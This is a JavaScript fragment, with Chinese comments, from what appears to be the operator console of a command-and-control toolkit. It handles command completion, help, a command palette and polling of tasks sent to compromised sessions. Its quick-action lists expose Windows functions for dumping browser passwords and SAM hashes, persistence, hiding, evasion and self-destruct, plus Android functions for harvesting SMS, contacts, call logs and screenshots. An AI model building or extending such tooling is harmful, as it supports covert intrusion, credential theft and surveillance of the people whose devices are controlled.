    pool = Object.keys(CMD_BY_NAME).concat(Object.keys(ALIAS)).sort();
  } else {
    const cmdName = tokenize(before)[0];
    const sp = CMD_BY_NAME[cmdName];
    if (!sp) return;
    const eq = word.indexOf("=");
    if (eq > 0) {
      // 值补全
      const key = word.slice(0, eq);
      const vals = (sp.enums && sp.enums[key]) || ENUM_VALS[key] || [];
      pool = vals.map(v => key + "=" + v);
    } else {
      pool = (sp.p || []).map(k => k + "=");
    }
  }

  const hits = pool.filter(x => x.toLowerCase().startsWith(word.toLowerCase()));
  if (!hits.length) return;

  // 连按 Tab 在同一批候选里轮转
  if (_tabState.prefix === word && _tabState.list.join() === hits.join()) {
    _tabState.idx = (_tabState.idx + 1) % hits.length;
  } else {
    _tabState = {prefix: word, list: hits, idx: 0, start: wordStart};
  }
  const pick = hits[_tabState.idx];
  // 唯一命中直接补全，多命中补到公共前缀
  let insert = pick;
  if (hits.length > 1) {
    insert = commonPrefix(hits);
    if (insert.length <= word.length) insert = pick;
  }
  inp.value = val.slice(0, wordStart) + insert + val.slice(caret);
  const pos = wordStart + insert.length;
  inp.setSelectionRange(pos, pos);

  if (hits.length > 1) {
    const el = $("tabhint");
    el.classList.add("on");
    el.innerHTML = hits.slice(0, 24).map((x, i) =>
      (i === _tabState.idx ? "<b>" + esc(x) + "</b>" : esc(x))).join("   ") +
      (hits.length > 24 ? "   …共 " + hits.length + " 项" : "");
  } else {
    hideTabHint();
  }
}
function commonPrefix(arr) {
  if (!arr.length) return "";
  let p = arr[0];
  for (const s of arr) {
    let i = 0;
    while (i < p.length && i < s.length && p[i] === s[i]) i++;
    p = p.slice(0, i);
    if (!p) break;
  }
  return p;
}

/* --------------------------------------------------------- help -------- */
function renderHelp(topic) {
  if (topic) {
    const sp = CMD_BY_NAME[topic] || CMD_BY_NAME[ALIAS[topic]];
    if (!sp) {
      term('<span class="err">没有 ' + esc(topic) + " 这条命令</span>");
      return;
    }
    let html = '<div><b>' + esc(sp.n) + "</b>  " + esc(sp.d) + "</div>" +
      '<div class="sys">用法  ' + esc(sp.u) + "</div>";
    if (sp.p && sp.p.length) {
      html += '<div class="sys">参数  ' + sp.p.map(esc).join("  ") + "</div>";
    }
    if (sp.b && sp.b.length) {
      html += '<div class="sys">位置参数（不给 key= 就按顺序吃）  ' +
        sp.b.map(esc).join(" → ") + "</div>";
    }
    if (sp.ex) html += '<div class="sys">例子  ' + esc(sp.ex) + "</div>";
    term(html);
    return;
  }
  // 全量：按分组渲染，一组一行标题 + 紧凑的命令名
  let html = '<div class="sys">共 ' + CMD_SPEC.length + ' 条。' +
    'help &lt;命令&gt; 看单条用法，Ctrl+K 打开命令面板，↑↓ 翻历史，Tab 补全。</div>';
  const order = ["recon","mobile","file","exec","cred","priv","lateral","persist",
                 "evasion","misc","stress","sys"];
  for (const g of order) {
    const items = CMD_SPEC.filter(c => c.g === g);
    if (!items.length) continue;
    html += '<div style="margin-top:6px"><span style="color:var(--brass);' +
      'font-size:9.5px;letter-spacing:.12em;text-transform:uppercase">' +
      esc(GROUP_NAMES[g] || g) + "</span></div>";
    html += '<div style="padding-left:2px">' + items.map(c =>
      '<span style="display:inline-block;min-width:104px;font-family:var(--font-mono);' +
      'font-size:11.5px;color:var(--acc)">' + esc(c.n) + "</span>" +
      '<span class="sys" style="font-size:11px">' + esc(c.d) + "</span>"
    ).join("<br>") + "</div>";
  }
  term(html);
}

/* ------------------------------------------------------ 命令面板 ------- */
function openPalette() {
  $("palette").classList.add("on");
  const q = $("pal-q");
  q.value = "";
  renderPalette("");
  setTimeout(() => q.focus(), 30);
}
function closePalette() {
  $("palette").classList.remove("on");
  $("cmd").focus();
}
function renderPalette(q) {
  const kw = q.trim().toLowerCase();
  const hit = CMD_SPEC.filter(c =>
    !kw || c.n.includes(kw) || c.d.toLowerCase().includes(kw) ||
    (c.u || "").toLowerCase().includes(kw));
  const order = ["recon","mobile","file","exec","cred","priv","lateral","persist",
                 "evasion","misc","stress","sys"];
  let html = "";
  for (const g of order) {
    const items = hit.filter(c => c.g === g);
    if (!items.length) continue;
    html += '<div class="pgrp"><div class="gh">' + esc(GROUP_NAMES[g] || g) +
      '<span style="color:var(--hair3)">' + items.length + "</span></div>" +
      '<div class="items">' + items.map(c =>
        '<div class="pit" data-cmd="' + esc(c.n) + '" title="' + esc(c.u) + '">' +
        '<span class="c">' + esc(c.n) + "</span>" +
        '<span class="d">' + esc(c.d) + "</span></div>").join("") +
      "</div></div>";
  }
  if (!html) html = '<div class="empty" style="padding:24px">没有匹配的命令</div>';
  $("pal-body").innerHTML = html;
  $("pal-body").querySelectorAll(".pit").forEach(el => {
    el.onclick = () => {
      const n = el.dataset.cmd;
      const sp = CMD_BY_NAME[n];
      $("cmd").value = n + " ";
      closePalette();
      // 面板里点命令后直接把用法摊在终端里，省得再 help 一次
      if (sp) term('<div><b>' + esc(sp.n) + "</b>  " + esc(sp.d) + "</div>" +
                   '<div class="sys">' + esc(sp.u) + "</div>" +
                   (sp.ex ? '<div class="sys">例子  ' + esc(sp.ex) + "</div>" : ""));
    };
  });
}

/* ------------------------------------------------------ 常用操作条 ----- */
const WIN_QUICK = [
  ["sysinfo", "sysinfo"], ["进程", "ps"], ["列目录", "ls ."],
  ["情报", "collect all"], ["端口", "portscan"], ["提权", "privs"],
  ["密码", "browserpass"], ["哈希", "samdump"], ["持久化", "persist auto"],
  ["事件驻留", "evtpersist add trigger=process"], ["隐藏", "hide"],
  ["内存隐藏", "memhide"], ["后渗透", "loot"],
  ["系统调用", "syscall"],
  ["内核层", "kernel action=status"],
  ["对抗", "evasion"], ["清痕自毁", "selfdestruct"],
];
const ANDROID_QUICK = [
  ["设备画像", "sysinfo"], ["情报全量", "collect scope=all"],
  ["应用列表", "collect scope=apps"], ["网络", "collect scope=net"],
  ["列目录", "ls ."], ["当前目录", "pwd"],
  ["短信", "sms limit=50"], ["联系人", "contacts limit=100"],
  ["通话记录", "calllog limit=50"], ["截屏", "screenshot"],
  ["持久化", "persist"], ["清痕自毁", "selfdestruct"],
];
let QUICK = WIN_QUICK;

/* 会话平台判定：Android Agent 上报 meta.lang=java；也兼容 os=Android。 */
function sessionTrack(s) {
  if (!s) return "win";
  const lang = String((s.meta && (s.meta.lang || s.meta.track)) || "").toLowerCase();
  if (lang === "java" || lang === "apk" || lang === "android") return "android";
  if (String(s.os || "").toLowerCase().indexOf("android") >= 0) return "android";
  if (lang === "py" || lang === "python") return "linux";
  return "win";
}
function currentTrack() {
  return sessionTrack(S.sessions.find(x => x.id === S.cur));
}
/* 切换选中会话时同步命令表、示例、补全和常用操作条。 */
function syncCmdTrack() {
  const tr = currentTrack();
  const s = S.sessions.find(x => x.id === S.cur);
  const can = s && Array.isArray(s.can) && s.can.length ? s.can : null;
  let spec = tr === "android" ? ANDROID_CMD_SPEC : WIN_CMD_SPEC;
  if (can) spec = spec.filter(c => can.indexOf(c.n) >= 0);
  applyCmdSpec(spec);
  const quick = tr === "android" ? ANDROID_QUICK : WIN_QUICK;
  QUICK = can
    ? quick.filter(q => can.indexOf(String(q[1]).split(" ")[0]) >= 0)
    : quick;
  const inp = $("cmd");
  if (inp) {
    inp.placeholder = tr === "android"
      ? "Android 命令：collect scope=all / shell getprop ro.product.model / sms limit=20 … Ctrl+K"
      : "直接输入命令，↑↓ 翻历史，Tab 补全，Ctrl+K 命令面板";
  }
  if (typeof renderChips === "function") renderChips();
  if (typeof hideTabHint === "function") hideTabHint();
  return tr;
}
function renderChips() {
  const box = $("chips");
  box.querySelectorAll("button").forEach(b => b.remove());
  QUICK.forEach(([label, cmd]) => {
    const b = document.createElement("button");
    b.textContent = label;
    b.title = cmd;
    b.onclick = () => {
      $("cmd").value = cmd;
      $("cmd").focus();
      const n = cmd.length;
      $("cmd").setSelectionRange(n, n);
    };
    box.appendChild(b);
  });
  const more = document.createElement("button");
  more.className = "more";
  more.textContent = "全部命令 ⌘K";
  more.onclick = openPalette;
  box.appendChild(more);
}


async function pollTask(tid, cmd) {
  // screenshot 返回 PNG 原始字节，文本通道会被替换字符毁掉，须走 ?b64=1 转 data URI
  const binary = (cmd === "screenshot") ||
    (currentTrack() === "android" && (cmd === "download" || cmd === "grab"));
  let tries = 0;
  const tick = async () => {
    tries++;
    try {
      const t = await api("/api/task/" + tid + (binary ? "?b64=1" : ""));
      if (t.status === 2 || t.status === 3 || tries > 120) {
        if (binary && t.output_b64 && t.output) {
          if (t.output.indexOf("iVBORw0KGgo") === 0) {
            term('<img alt="screenshot" style="max-width:100%;border:1px solid #222a3a;' +
                 'border-radius:6px;margin:4px 0" src="data:image/png;base64,' +
                 t.output + '">');
          } else if (cmd === "screenshot") {
            // Android 普通应用通常无权 screencap：这里是 UTF-8 失败说明。
            let txt = "（截屏无权限或失败）";
            try {
              const raw = atob(t.output);
              const u8 = Uint8Array.from(raw, ch => ch.charCodeAt(0));
              txt = new TextDecoder("utf-8").decode(u8);
            } catch (e) {}
            term(esc(txt));
          } else {
            const n = Math.floor((t.output.length * 3) / 4);
            term('<span class="sys">（收到二进制输出 ' + Math.max(0, n - 2) +
                 ' 字节；可在任务输出中查看，截图 PNG 会直接预览）</span>');
          }
          return;
        }
        const out = t.output || "";
        term(out ? esc(out) : '<span class="sys">（无输出）</span>',
             t.status === 3 ? "err" : "");
        return;
      }
    } catch (e) {
      term('<span class="err">' + esc(e.message) + "</span>");
      return;
    }
    setTimeout(tick, 700);
  };
  setTimeout(tick, 500);
}
